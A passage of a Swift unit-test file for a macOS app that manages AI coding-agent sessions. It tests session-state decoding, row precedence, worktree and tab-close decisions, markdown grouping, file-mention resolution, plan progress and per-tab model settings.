        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"idle","graphUsage":{"graphCalls":4,"fileReads":2,"bashReads":10,"ratio":3},"plan":{"done":2,"total":5,"open":3,"lastTodoAt":"2026-09-30T08:00:00.000Z","seeded":true}}]}"#.utf8))!
        l.apply(snapshot: rows, now: t0, graceSeconds: 5)
        let e = l["s"]!
        runner.expect(e.graphUsage, equals: SessionGraphUsage(graphCalls: 4, fileReads: 2, bashReads: 10, ratio: 3), "graphUsage lands")
        runner.expect(e.plan?.open == 3 && e.plan?.seeded == true, "open + seeded land")
        let todo = SessionLedger.parseISO("2026-09-30T08:00:00.000Z")!
        let p = e.plan!
        runner.expect(p.isStale(now: todo.addingTimeInterval(3600), lastActivity: todo.addingTimeInterval(3000)), "worked for 50 min since the list moved → stale")
        runner.expect(!p.isStale(now: todo.addingTimeInterval(3600), lastActivity: todo.addingTimeInterval(-60)), "no work since → resting, not stale")
        runner.expect(!p.isStale(now: todo.addingTimeInterval(600), lastActivity: todo.addingTimeInterval(500)), "10 min is not stale")
        l.setPlan("s", done: 3, total: 5)
        runner.expect(l["s"]?.plan?.lastTodoAt == "2026-09-30T08:00:00.000Z" && l["s"]?.plan?.open == 2, "a local tick keeps the watermark")
    }
    runner.test("ADR-0138 — a snapshot carries the skills the brief named; a row without them clears the field") {
        var l = SessionLedger()
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"idle","skills":{"required":["ponytail","pr-review"],"used":["pr-review"],"missing":["ponytail"],"first":["ponytail"]}}]}"#.utf8))!
        l.apply(snapshot: rows, now: t0, graceSeconds: 5)
        runner.expect(l["s"]?.skills, equals: SessionSkills(required: ["ponytail", "pr-review"], used: ["pr-review"], missing: ["ponytail"], first: ["ponytail"]), "skills land, with the start skills")
        let older = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"idle","skills":{"required":["a"],"used":[],"missing":["a"]}}]}"#.utf8))!
        l.apply(snapshot: older, now: t0, graceSeconds: 5)
        runner.expect(l["s"]?.skills, equals: SessionSkills(required: ["a"], used: [], missing: ["a"]), "a row without start skills still decodes")
        let again = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"idle"}]}"#.utf8))!
        l.apply(snapshot: again, now: t0, graceSeconds: 5)
        runner.expect(l["s"]?.skills == nil, "an older sidecar's row clears it")
    }
    runner.test("a snapshot carries activity for the live turn") {
        var l = SessionLedger()
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"working","turn":{"turnId":"t"},"activity":{"state":"tool","tool":"Read","turnId":"t"}}]}"#.utf8))!
        l.apply(snapshot: rows, now: t0)
        runner.expect(l["s"]?.brainState == "tool" && l["s"]?.activityTool == "Read", "snapshot activity lands")
    }
    runner.test("a snapshot carries the derived worktree state") {
        var l = SessionLedger()
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"idle","worktree":{"slug":"x","branch":"marvin/tab/x","state":"ready","commits":3,"dirty":false,"base":"abc","behind":2,"closed":true}}]}"#.utf8))!
        l.apply(snapshot: rows, now: t0)
        runner.expect(l["s"]?.worktree?.state == "ready" && l["s"]?.worktree?.commits == 3 && l["s"]?.worktree?.behind == 2, "worktree lands")
    }
    runner.test("a snapshot marks interrupted sessions") {
        var l = SessionLedger()
        let rows = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"s","state":"interrupted","lastTurn":{"turnId":"t","outcome":"interrupted"}}]}"#.utf8))!
        l.apply(snapshot: rows, now: t0)
        runner.expect(l["s"]?.interrupted == true, "interrupted")
    }
}

runner.suite("replay-banner") {
    // ADR-0107 addendum 4 — the banner belongs to the last terminal event.
    runner.test("only a trailing error banners; a later turn supersedes it") {
        runner.expect(ReplayBanner.trailing([]) == nil, "empty transcript")
        runner.expect(ReplayBanner.trailing([.started, .error(message: "boom", interrupted: false)]) == "boom", "trailing error shows")
        runner.expect(ReplayBanner.trailing([
            .started, .error(message: "boom", interrupted: false), .started, .completed,
        ]) == nil, "a later completed turn clears the old failure")
        runner.expect(ReplayBanner.trailing([
            .started, .error(message: "old", interrupted: false), .started,
        ]) == nil, "a turn that started and is still running clears it")
        runner.expect(ReplayBanner.trailing([
            .error(message: "first", interrupted: false), .started, .error(message: "second", interrupted: false),
        ]) == "second", "the newest failure wins")
    }
    runner.test("an interrupted turn leaves the banner to the Resume chip") {
        runner.expect(ReplayBanner.trailing([.started, .error(message: "cut off", interrupted: true)]) == nil, "interrupted is silent")
        runner.expect(ReplayBanner.trailing([
            .started, .error(message: "real failure", interrupted: false), .started, .error(message: "cut off", interrupted: true),
        ]) == nil, "an interruption after a failure still clears")
    }
}

runner.suite("session-row-state") {
    func entry(_ f: (inout SessionEntry) -> Void) -> SessionEntry { var e = SessionEntry(id: "s"); f(&e); return e }
    runner.test("precedence: needs-you > working > interrupted > failed > draft > idle") {
        runner.expect(SessionRowStateDeriver.derive(entry { $0.liveTurnId = "t"; $0.pendingConfirms["u"] = PendingConfirmInfo(turnId: "t", toolUseId: "u", toolName: "Bash") }) == .needsYou(1), "needs you")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.liveTurnId = "t"; $0.interrupted = true }) == .working, "working")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.interrupted = true; $0.lastOutcome = .error }) == .interrupted, "interrupted")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .error }) == .failed, "failed")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.lastOutcome = .cancelled }) == .idle, "cancelled reads idle")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.isDraft = true }) == .draft, "draft")
        runner.expect(SessionRowStateDeriver.derive(entry { _ in }) == .idle, "idle")
    }
    // ADR-0130 — `waiting` and `done` come from the wire state; an unknown state reads idle.
    runner.test("a waiting row and a done row are mapped from the wire; an unknown state stays idle") {
        var l = SessionLedger()
        let json = #"{"rows":[{"marvinSessionId":"w","state":"waiting","waitingOn":{"kind":"job","label":"build","since":"2026-11-11T10:00:00.000Z"}},{"marvinSessionId":"d","state":"done","lastTurn":{"turnId":"t","outcome":"completed","marker":"scope-met"}},{"marvinSessionId":"u","state":"quarantined-by-a-newer-sidecar"},{"marvinSessionId":"e","state":"failed","lastTurn":{"turnId":"t","outcome":"error"},"waitingOn":{"kind":"wakeup"}}]}"#
        l.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(json.utf8))!, now: Date())
        runner.expect(SessionRowStateDeriver.derive(l["w"]!), equals: SessionRowState.waiting, "waiting")
        runner.expect(l["w"]?.waitingOn?.kind, equals: "job", "what it waits on")
        runner.expect(l["w"]?.waitingOn?.label, equals: "build", "its label")
        runner.expect(SessionRowStateDeriver.derive(l["d"]!), equals: SessionRowState.done, "done")
        runner.expect(SessionRowStateDeriver.derive(l["u"]!), equals: SessionRowState.idle, "unknown state reads idle")
        runner.expect(SessionRowStateDeriver.derive(l["e"]!), equals: SessionRowState.failed, "failed outranks waiting")
        let later = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"w","state":"idle"}]}"#.utf8))!
        l.apply(snapshot: later, now: Date())
        runner.expect(SessionRowStateDeriver.derive(l["w"]!), equals: SessionRowState.idle, "the wait clears with the next snapshot")
    }
    runner.test("a live turn outranks waiting and done; waiting sorts before idle and done") {
        runner.expect(SessionRowStateDeriver.derive(entry { $0.liveTurnId = "t"; $0.waitingOn = .init(kind: "job"); $0.isDone = true }) == .working, "live wins")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.waitingOn = .init(kind: "job"); $0.isDone = true }) == .waiting, "waiting outranks done")
        let ranks = [SessionRowState.done, .idle, .waiting, .failed].sorted { $0.sortRank < $1.sortRank }
        runner.expect(ranks == [.failed, .waiting, .idle, .done], "ordering")
    }
    // ADR-0130 milestone 2 — an attention item is a stopped tab waiting on the user.
    runner.test("an attention row counts as needs-you, carries its excerpt, outranks waiting and done, and clears") {
        var l = SessionLedger()
        let json = #"{"rows":[{"marvinSessionId":"a","state":"awaiting-you","attention":{"kind":"prose-question","excerpt":"Shall I go ahead with step 1?","since":"2026-11-11T10:00:00.000Z"},"lastTurn":{"turnId":"t","outcome":"completed","marker":"scope-met"}},{"marvinSessionId":"b","state":"idle"}]}"#
        l.apply(snapshot: SessionWatchRowWire.decodeSnapshot(Data(json.utf8))!, now: Date())
        runner.expect(SessionRowStateDeriver.derive(l["a"]!), equals: SessionRowState.needsYou(1), "attention reads needs-you")
        runner.expect(l["a"]?.attention?.excerpt, equals: "Shall I go ahead with step 1?", "the excerpt")
        runner.expect(l["a"]?.attention?.kind, equals: "prose-question", "the kind")
        runner.expect(l.needsYouCount, equals: 1, "it counts toward the badge")
        runner.expect(SessionRowStateDeriver.derive(l["b"]!), equals: SessionRowState.idle, "no attention reads idle")
        runner.expect(SessionRowStateDeriver.derive(entry { $0.waitingOn = .init(kind: "job"); $0.isDone = true; $0.attention = .init(kind: "chain-cap", excerpt: "x") }) == .needsYou(1), "attention outranks waiting and done")
        var dismissed = l
        dismissed.clearAttention("a")
        runner.expect(dismissed["a"]?.attention == nil, "dismissing clears it")
        l.apply(.registered(sessionId: "a", turnId: "t2", kind: "human", startedAt: 0), now: Date())
        runner.expect(l["a"]?.attention == nil, "a turn starting clears it")
        let later = SessionWatchRowWire.decodeSnapshot(Data(#"{"rows":[{"marvinSessionId":"a","state":"idle"}]}"#.utf8))!
        l.apply(snapshot: later, now: Date())
        runner.expect(SessionRowStateDeriver.derive(l["a"]!), equals: SessionRowState.idle, "the next snapshot restates it")
    }
    runner.test("sort rank puts attention first") {
        let ranks = [SessionRowState.idle, .needsYou(2), .draft, .working, .failed, .interrupted].sorted { $0.sortRank < $1.sortRank }
        runner.expect(ranks.first == .needsYou(2) && ranks.last == .draft, "ordering")
    }
}

runner.suite("session-idle-collapse") {
    let now = Date(timeIntervalSince1970: 10_000)
    func row(_ id: String, _ s: SessionRowState, age: TimeInterval? = nil) -> SessionIdleCollapse.Row {
        SessionIdleCollapse.Row(id: id, state: s, idleSince: age.map { now.addingTimeInterval(-$0) })
    }
    runner.test("the first three idle rows stay; older ones past 30 s collapse; selected never collapses") {
        let rows = [row("w", .working), row("i1", .idle, age: 100), row("i2", .idle, age: 100), row("i3", .idle, age: 100),
                    row("i4", .idle, age: 29), row("i5", .idle, age: 30), row("sel", .idle, age: 500)]
        let p = SessionIdleCollapse.partition(rows, selected: "sel", now: now, expanded: false)
        runner.expect(p.visible, equals: ["w", "i1", "i2", "i3", "i4", "sel"], "visible in input order")
        runner.expect(p.collapsed, equals: ["i5"], "only the old, non-selected extra idle row")
    }
    runner.test("a done row collapses with idle rows; a waiting row never does") {
        let rows = [row("a", .idle, age: 999), row("b", .idle, age: 999), row("c", .done, age: 999), row("d", .done, age: 999), row("w", .waiting, age: 999)]
        let p = SessionIdleCollapse.partition(rows, selected: nil, now: now, expanded: false)
        runner.expect(p.collapsed, equals: ["d"], "the fourth idle-or-done row collapses")
        runner.expect(p.visible.contains("w"), "waiting stays")
    }
    runner.test("expanded shows everything; a working row is never collapsed") {
        let rows = [row("a", .idle, age: 999), row("b", .idle, age: 999), row("c", .idle, age: 999), row("d", .idle, age: 999), row("e", .working)]
        runner.expect(SessionIdleCollapse.partition(rows, selected: nil, now: now, expanded: true).collapsed.isEmpty, "expanded")
        let p = SessionIdleCollapse.partition(rows, selected: nil, now: now, expanded: false)
        runner.expect(p.collapsed, equals: ["d"], "fourth old idle collapses")
        runner.expect(p.visible.contains("e"), "working stays")
    }
}

runner.suite("session-cwd-policy") {
    let wt = SessionTreeWire(mode: .worktree, slug: "x", path: "/proj/.marvin/worktrees/tab-x", branch: "marvin/tab/x", base: "abc")
    runner.test("shared → the project root; an override wins everywhere") {
        runner.expect(SessionCwdPolicy.resolve(mode: .shared, tree: nil, present: nil, projectWorkDir: "/proj") == .cwd("/proj"), "shared")
        runner.expect(SessionCwdPolicy.resolve(mode: .worktree, tree: wt, present: true, projectWorkDir: "/proj", override: "/elsewhere") == .cwd("/elsewhere"), "override")
        runner.expect(SessionCwdPolicy.resolve(mode: .worktree, tree: wt, present: true, projectWorkDir: "/proj", override: "") == .cwd(wt.path!), "empty override ignored")
    }
    runner.test("isolated: the worktree when present, needsWorktree when none, missing when gone — never the root") {
        runner.expect(SessionCwdPolicy.resolve(mode: .worktree, tree: wt, present: true, projectWorkDir: "/proj") == .cwd(wt.path!), "present")
        runner.expect(SessionCwdPolicy.resolve(mode: .worktree, tree: wt, present: nil, projectWorkDir: "/proj") == .cwd(wt.path!), "unknown presence still runs there")
        runner.expect(SessionCwdPolicy.resolve(mode: .worktree, tree: nil, present: nil, projectWorkDir: "/proj") == .needsWorktree, "no tree yet")
        runner.expect(SessionCwdPolicy.resolve(mode: .worktree, tree: wt, present: false, projectWorkDir: "/proj") == .worktreeMissing(branch: "marvin/tab/x"), "gone")
        runner.expect(SessionCwdPolicy.resolve(mode: .worktree, tree: wt, present: true, projectWorkDir: nil) == .noProject, "no project")
    }
}

runner.suite("session-title") {
    runner.test("attachment mentions are not a title; a tab branch humanises") {
        runner.expect(SessionTitle.stripAttachmentMentions("@/Users/x/.marvin/attachments/6B57DF3 review this spec") == "review this spec", "strips leading mention")
        runner.expect(SessionTitle.stripAttachmentMentions("@/Users/x/a.json @~/b.json") == "", "only mentions → empty")
        runner.expect(SessionTitle.stripAttachmentMentions("plan the backlog") == "plan the backlog", "plain text unchanged")
        runner.expect(SessionTitle.humanised(branch: "marvin/tab/fix-the-thing") == "fix the thing", "humanised")
        runner.expect(SessionTitle.humanised(branch: "main") == "main", "other branches unchanged")
    }
}

runner.suite("tab-close-decision") {
    // ADR-0111 — nothing survives a tab unless it holds a commit.
    func wt(state: String = "session", commits: Int = 0, dirty: Bool = false, mergedInto: String? = nil, closed: Bool = false) -> SessionWatchRowWire.Worktree {
        SessionWatchRowWire.Worktree(slug: "x", branch: "marvin/tab/x", state: state, commits: commits, dirty: dirty, base: "abc", behind: 0, closed: closed, mergedInto: mergedInto)
    }
    func d(live: Bool = false, mode: SessionMode = .worktree, worktree: SessionWatchRowWire.Worktree? = nil, target: String? = "main") -> TabCloseDecision.Outcome {
        TabCloseDecision.decide(isLive: live, mode: mode, worktree: worktree, target: target)
    }
    // 2026-10-30 — the supervisor closed a tab through the API with "keep"; the
    // tab stayed in the app's strip, and closing it there 13 minutes later
    // asked again and sent `discard`, which deleted the kept branch.
    runner.test("a tab the server already closed just closes: its tree's fate was decided") {
        runner.expect(d(worktree: wt(state: "ready", commits: 12, closed: true)) == .closeNow, "kept branch is not re-asked")
        runner.expect(d(worktree: wt(state: "empty", closed: true)) == .closeNow, "empty kept tree: the sweep reclaims it, not the client")
        runner.expect(d(worktree: wt(state: "merged", commits: 2, mergedInto: "main", closed: true)) == .closeNow, "merged kept tree likewise")
    }
    runner.test("shared, no worktree yet, or a live turn decide before anything else") {
        runner.expect(d(mode: .shared, worktree: wt()) == .closeNow, "shared closes")
        runner.expect(d(worktree: nil) == .closeNow, "no tree yet closes")
        runner.expect(d(live: true, worktree: wt(commits: 3)) == .stopTurnFirst, "live turn first")
    }
    runner.test("a tree holding nothing is discarded without asking") {
        runner.expect(d(worktree: wt(commits: 0, dirty: false)) == .reclaimSilently, "empty and clean")
        runner.expect(d(worktree: wt(state: "merged", commits: 2, dirty: false, mergedInto: "main")) == .reclaimSilently, "merged and clean")
        // An open tab's tree reads `session` while it is open; the sidecar
        // still says where its commits went (squash merges included).
        runner.expect(d(worktree: wt(state: "session", commits: 2, dirty: false, mergedInto: "main")) == .reclaimSilently, "open tab, already merged")
    }
    runner.test("work asks; keep is first and the merge names its target") {
        if case .offer(let a, let note) = d(worktree: wt(commits: 0, dirty: true)) {
            runner.expect(a, equals: [.keepBranch, .discard], "dirty, no commits: no merge offered")
            runner.expect(note.contains("work in progress"), "keep commits WIP")
        } else { runner.expect(false, "dirty offers") }
        if case .offer(let a, let note) = d(worktree: wt(commits: 2, dirty: false), target: "fix/thing") {
            runner.expect(a, equals: [.keepBranch, .merge, .discard], "commits: keep first")
            runner.expect(note.contains("fix/thing"), "merge names the target")
            runner.expect(note.contains("2 commits"), "counts commits")
        } else { runner.expect(false, "commits offer") }
        if case .offer(let a, _) = d(worktree: wt(commits: 2, dirty: true)) {
            runner.expect(a, equals: [.keepBranch, .merge, .discard], "commits and dirty")
        } else { runner.expect(false, "dirty commits offer") }
        if case .offer(let a, _) = d(worktree: wt(state: "merged", commits: 2, dirty: true, mergedInto: "main")) {
            runner.expect(a, equals: [.keepBranch, .discard], "merged but dirty: nothing to merge again")
        } else { runner.expect(false, "merged dirty offers") }
    }
}

runner.suite("brain-state-gate") {
    runner.test("a session that is not on screen cannot drive the brain") {
        runner.expect(BrainStateGate.accepts(writer: "b", active: "a"), equals: false,
                      "another session's turn is an answer to a different question")
        runner.expect(BrainStateGate.accepts(writer: "a", active: "a"), equals: true,
                      "the selected session drives it")
    }

    runner.test("nil on either side is allowed") {
        // Teardown must still be able to idle, and a brand-new chat reports
        // progress before the server has given it an id.
        runner.expect(BrainStateGate.accepts(writer: nil, active: "a"), equals: true,
                      "no session in particular")
        runner.expect(BrainStateGate.accepts(writer: "a", active: nil), equals: true,
                      "nothing selected to contradict")
        runner.expect(BrainStateGate.accepts(writer: nil, active: nil), equals: true, "boot")
    }
}


runner.suite("markdown-flow") {
    let para = MarkdownBlock.paragraph("p")
    let head = MarkdownBlock.heading(level: 2, text: "h")
    let list = MarkdownBlock.list(items: ["a", "b"], ordered: false)
    let code = MarkdownBlock.code(language: "swift", content: "let x = 1")
    let rule = MarkdownBlock.rule

    runner.test("consecutive prose becomes ONE run, so a drag can cross it") {
        let groups = MarkdownFlow.group([head, para, list])
        runner.expect(groups.count, equals: 1, "heading + paragraph + list share a text view")
        runner.expect(groups.first == .flow([head, para, list]), equals: true, "in order")
    }

    runner.test("a code block breaks the run and stands alone") {
        let groups = MarkdownFlow.group([para, code, para])
        runner.expect(groups.count, equals: 3, "prose, code, prose")
        runner.expect(groups[1] == .standalone(code), equals: true, "code keeps its own view")
    }

    runner.test("a lone paragraph is still a flow, not a standalone") {
        // The distinction is how it is laid out, not how many there are.
        runner.expect(MarkdownFlow.group([para]) == [.flow([para])], equals: true, "one prose block")
    }

    runner.test("runs on both sides of a rule stay separate") {
        let groups = MarkdownFlow.group([para, para, rule, para])
        runner.expect(groups.count, equals: 3, "two prose runs split by the rule")
        runner.expect(groups[0] == .flow([para, para]), equals: true, "the first run merges both")
    }

    runner.test("empty input yields no groups, and never an empty run") {
        runner.expect(MarkdownFlow.group([]).isEmpty, equals: true, "nothing in, nothing out")
    }

    runner.test("quotes and tables are not flowable") {
        runner.expect(MarkdownFlow.isFlowable(.quote("q")), equals: false,
                      "its bar is an overlay on the view and would span neighbours")
        runner.expect(MarkdownFlow.isFlowable(.table(headers: ["h"], rows: [])), equals: false, "own layout")
        runner.expect(MarkdownFlow.isFlowable(para), equals: true, "prose is")
    }
}


runner.suite("file-mention-resolver") {
    let paths = [
        "sidecar/packages/runtime/src/sdk-runner.ts",
        "sidecar/src/app/api/chat/route.ts",
        "sidecar/src/index.ts",
        "macos/MARVIN/Bridge.swift",
        "docs/index.ts",
    ]
    let index = FileMentionResolver.buildIndex(paths)
    let rel = Set(paths)
    func resolve(_ m: String) -> [String] {
        FileMentionResolver.candidates(for: m, workDir: "/w", index: index, relativePaths: rel)
    }

    runner.test("a bare basename resolves to the file wherever it lives") {
        runner.expect(resolve("sdk-runner.ts"),
                      equals: ["/w/sidecar/packages/runtime/src/sdk-runner.ts"],
                      "the case a model actually writes")
    }

    runner.test("an exact relative path wins outright") {
        runner.expect(resolve("sidecar/src/index.ts"), equals: ["/w/sidecar/src/index.ts"],
                      "no other candidate is considered")
        runner.expect(resolve("./sidecar/src/index.ts"), equals: ["/w/sidecar/src/index.ts"],
                      "a leading ./ is the same path")
    }

    runner.test("a partial path must match WHOLE trailing segments") {
        // The bug this rule exists to prevent: a string suffix would resolve
        // `runner.ts` onto `sdk-runner.ts`, and a link that opens the wrong
        // file is worse than no link.
        runner.expect(resolve("runner.ts").isEmpty, equals: true, "not a segment of any path")
        runner.expect(FileMentionResolver.hasTrailingSegments(["index.ts"], in: "docs/index.ts"),
                      equals: true, "trailing segment matches")
        runner.expect(FileMentionResolver.hasTrailingSegments(["src", "index.ts"], in: "websrc/index.ts"),
                      equals: false, "websrc is not src")
    }

    runner.test("an ambiguous basename returns every match, shallowest first") {
        let hits = resolve("index.ts")
        runner.expect(hits.count, equals: 2, "both are offered, neither is guessed at")
        runner.expect(hits.first, equals: "/w/docs/index.ts", "shallowest first, then alphabetical")
    }

    runner.test("an unknown name links nothing") {
        runner.expect(resolve("nope.ts").isEmpty, equals: true, "a link that opens nothing is worse than text")
        runner.expect(resolve("").isEmpty, equals: true, "empty mention")
    }

    runner.test("an absolute path is already an answer") {
        runner.expect(resolve("/etc/hosts"), equals: ["/etc/hosts"], "passed through")
    }
}


runner.suite("plan-file-completed-steps") {
    let file = """
    1. [x] **Pre-flight facts (read-only):** confirm the proxy timeout.
    2. [ ] **Write the ADR** for the behaviour change.
    3. [x] Backend — the budget.
    """

    runner.test("recovers exactly the ticked steps") {
        let done = PlanFile.completedStepIds(inRenderedFile: file)
        runner.expect(done.count, equals: 2, "two of three are ticked")
        runner.expect(done.contains(PlanProgress.normalize("Backend — the budget.")),
                      equals: true, "keyed the way PlanStep.id is derived")
        runner.expect(done.contains(PlanProgress.normalize("**Write the ADR** for the behaviour change.")),
                      equals: false, "an unticked step is not recovered")
    }

    runner.test("keys on content, not on the step number") {
        // A plan revised between sessions renumbers while its steps keep their
        // identity — recovering by number would carry progress onto whatever
        // step sits at that position now, which is worse than carrying none.
        let renumbered = "7. [x] Backend — the budget.\n8. [ ] Ship it."
        let done = PlanFile.completedStepIds(inRenderedFile: renumbered)
        runner.expect(done.contains(PlanProgress.normalize("Backend — the budget.")),
                      equals: true, "same step, different number, still recovered")
    }

    runner.test("bullet markers count too, and nothing else does") {
        runner.expect(PlanFile.completedStepIds(inRenderedFile: "- [x] Did a thing").count,
                      equals: 1, "bullets are a marker render writes")
        runner.expect(PlanFile.completedStepIds(inRenderedFile: "Some prose [x] mid-sentence").isEmpty,
                      equals: true, "a checkbox in prose is not a step")
        runner.expect(PlanFile.completedStepIds(inRenderedFile: "1. [x]   ").isEmpty,
                      equals: true, "a ticked step with no text has no identity")
    }

    runner.test("an unrendered plan yields nothing rather than guessing") {
        runner.expect(PlanFile.completedStepIds(inRenderedFile: "1. Do the thing\n2. Do the other").isEmpty,
                      equals: true, "no checkboxes means no recorded progress")
    }
}


runner.suite("session-posture") {
    let defaults = SessionPosture.fallback

    runner.test("a session with no record inherits the defaults") {
        var store = SessionPostureStore()
        runner.expect(store.posture(for: "s1") == nil, equals: true, "nothing stored yet")
        store.set(defaults, for: "s1")
        runner.expect(store.posture(for: "s1") == defaults, equals: true, "round-trips")
    }

    runner.test("one session's change leaves the others alone") {
        var store = SessionPostureStore()
        var plan = defaults
        plan.mode = "plan"
        store.set(plan, for: "planning-tab")
        store.set(defaults, for: "working-tab")
        runner.expect(store.posture(for: "planning-tab")?.mode, equals: "plan", "the tab that was switched")
        runner.expect(store.posture(for: "working-tab")?.mode, equals: "agent", "the tab that was not")
    }

    runner.test("touching a session moves it to the front") {
        var store = SessionPostureStore()
        store.set(defaults, for: "a")
        store.set(defaults, for: "b")
        runner.expect(store.sessionIds, equals: ["b", "a"], "most recent first")
        store.set(defaults, for: "a")
        runner.expect(store.sessionIds, equals: ["a", "b"], "re-set promotes rather than duplicates")
        runner.expect(store.count, equals: 2, "no duplicate entry")
    }

    runner.test("the store is capped, and the oldest session is what goes") {
        var store = SessionPostureStore()
        for i in 0..<(SessionPostureStore.capacity + 5) { store.set(defaults, for: "s\(i)") }
        runner.expect(store.count, equals: SessionPostureStore.capacity, "capped")
        runner.expect(store.posture(for: "s0") == nil, equals: true, "the oldest was evicted")
        runner.expect(store.posture(for: "s\(SessionPostureStore.capacity + 4)") != nil,
                      equals: true, "the newest survived")
    }

    runner.test("seeding never overwrites what the user already chose here") {
        var store = SessionPostureStore()
        var local = defaults
        local.mode = "ask"
        store.set(local, for: "s1")
        var fromServer = defaults
        fromServer.mode = "plan"
        runner.expect(store.seedIfAbsent(fromServer, for: "s1"), equals: false, "declined")
        runner.expect(store.posture(for: "s1")?.mode, equals: "ask", "local record wins")
        runner.expect(store.seedIfAbsent(fromServer, for: "s2"), equals: true, "accepted for an unknown tab")
        runner.expect(store.posture(for: "s2")?.mode, equals: "plan", "server posture adopted")
    }

    runner.test("an empty session id is not a session") {
        var store = SessionPostureStore()
        store.set(defaults, for: "")
        runner.expect(store.count, equals: 0, "nothing filed under nothing")
    }

    runner.test("persistence survives a round trip, and junk decodes as empty") {
        var store = SessionPostureStore()
        var p = defaults
        p.executorModel = "claude-opus-5"
        p.thinkingMode = "max"
        store.set(p, for: "s1")
        let restored = SessionPostureStore.decode(store.jsonString)
        runner.expect(restored.posture(for: "s1")?.executorModel, equals: "claude-opus-5", "model kept")
        runner.expect(restored.posture(for: "s1")?.thinkingMode, equals: "max", "effort kept")
        runner.expect(SessionPostureStore.decode("not json").count, equals: 0, "a corrupt pref reads as empty")
        runner.expect(SessionPostureStore.decode(nil).count, equals: 0, "an absent pref reads as empty")
    }

    runner.test("a partial wire record fills its gaps from the defaults") {
        var base = defaults
        base.executorModel = "claude-sonnet-5"
        base.personality = "neutral"
        let wire = SessionPostureWire(model: "", personality: nil, mode: "plan")
        let resolved = wire.resolved(against: base)
        runner.expect(resolved.mode, equals: "plan", "what the server knew")
        runner.expect(resolved.executorModel, equals: "claude-sonnet-5", "an empty model is not a choice")
        runner.expect(resolved.personality, equals: "neutral", "a missing field falls back")
    }

    runner.test("a tab in Plan is taken over with its own model, not the advisor's") {
        var base = defaults
        base.executorModel = "claude-haiku-5-5"
        func resolved(_ wire: SessionPostureWire) -> String? { wire.resolved(against: base).executorModel }
        let (own, planner) = ("claude-sonnet-5-6", "claude-opus-5-6")
        runner.expect(resolved(SessionPostureWire(model: planner, executorModel: own, advisorModel: planner, mode: "plan")),
                      equals: own, "the tab's own")
        runner.expect(resolved(SessionPostureWire(model: planner, advisorModel: planner, mode: "plan")),
                      equals: "claude-haiku-5-5", "not recorded, so not known")
        runner.expect(resolved(SessionPostureWire(model: planner, advisorModel: planner, mode: "agent")),
                      equals: planner, "outside Plan the turn runs on the tab's own")
        runner.expect(resolved(SessionPostureWire(model: planner, mode: "plan")),
                      equals: planner, "and in Plan without an advisor")
    }

    runner.test("nil advisor fields stay nil rather than inheriting") {
        var base = defaults
        base.advisorModel = "claude-opus-5"
        base.advisorThinkingMode = "max"
        let resolved = SessionPostureWire(mode: "agent").resolved(against: base)
        runner.expect(resolved.advisorModel == nil, equals: true, "no advisor means no advisor")
        runner.expect(resolved.advisorThinkingMode == nil, equals: true, "and it follows the executor")
    }
}

runner.suite("session-tab-navigation") {
    let tabs = ["a", "b", "c"]
    func step(_ from: String?, _ d: SessionTabNavigation.Direction, _ list: [String] = ["a", "b", "c"]) -> String? {
        SessionTabNavigation.step(from: from, in: list, d)
    }

    runner.test("steps to the neighbour in both directions") {
        runner.expect(step("a", .next), equals: "b", "forward")
        runner.expect(step("b", .previous), equals: "a", "back")
        runner.expect(step("b", .next), equals: "c", "forward again")
    }

    runner.test("wraps at both ends") {
        runner.expect(step("c", .next), equals: "a", "past the last is the first")
        runner.expect(step("a", .previous), equals: "c", "before the first is the last")
    }

    runner.test("a single tab has nowhere to go") {
        runner.expect(step("only", .next, ["only"]) == nil, equals: true, "next is a no-op")
        runner.expect(step("only", .previous, ["only"]) == nil, equals: true, "previous is a no-op")
    }

    runner.test("no open tabs is not a crash") {
        runner.expect(step("a", .next, []) == nil, equals: true, "nothing to step to")
        runner.expect(step(nil, .next, []) == nil, equals: true, "and nothing selected either")
    }

    runner.test("a selection that is not in the strip still lands somewhere") {
        // A freshly minted draft is selected before it joins the strip, and a
        // session can be closed from the Sessions pane while it is on screen.
        runner.expect(step(nil, .next), equals: "a", "next enters at the front")
        runner.expect(step(nil, .previous), equals: "c", "previous enters at the back")
        runner.expect(step("gone", .next), equals: "a", "an unknown id is not an error")
        runner.expect(step("gone", .previous), equals: "c", "either way")
    }

    runner.test("two tabs alternate rather than sticking") {
        runner.expect(step("a", .next, tabs.prefix(2).map { $0 }), equals: "b", "forward")
        runner.expect(step("b", .next, tabs.prefix(2).map { $0 }), equals: "a", "wraps back")
    }
}

// MARK: - IntegrationJobStatus (ADR-0109 amendment — "how do I know it's working?")

runner.suite("integration-job-status") {
    func line(_ phase: String, current: String? = nil, done: Int = 0, total: Int = 0, ms: Int = 0, kind: String = "prepare-mr") -> String {
        IntegrationJobStatus.line(kind: kind, phase: phase, current: current, done: done, total: total, elapsedMs: ms)
    }

    runner.test("counts the branch being worked, not the ones already done") {
        // "3 of 6" while the third is in flight — a user reading "2 of 6"
        // during the third one's squash is being told the wrong thing.
        runner.expect(
            line("squashing", current: "marvin/tab/fix-flags", done: 2, total: 6, ms: 72_000),
            equals: "Squashing 3 of 6 · marvin/tab/fix-flags · 1m 12s",
            "squash names the branch and the position"
        )
        runner.expect(
            line("merging", current: "marvin/tab/a", done: 0, total: 2, ms: 8_000, kind: "merge-all"),
            equals: "Merging 1 of 2 · marvin/tab/a · 8s",
            "merge all reads the same way"
        )
        runner.expect(
            line("squashing", current: "marvin/tab/z", done: 5, total: 6, ms: 1_000),
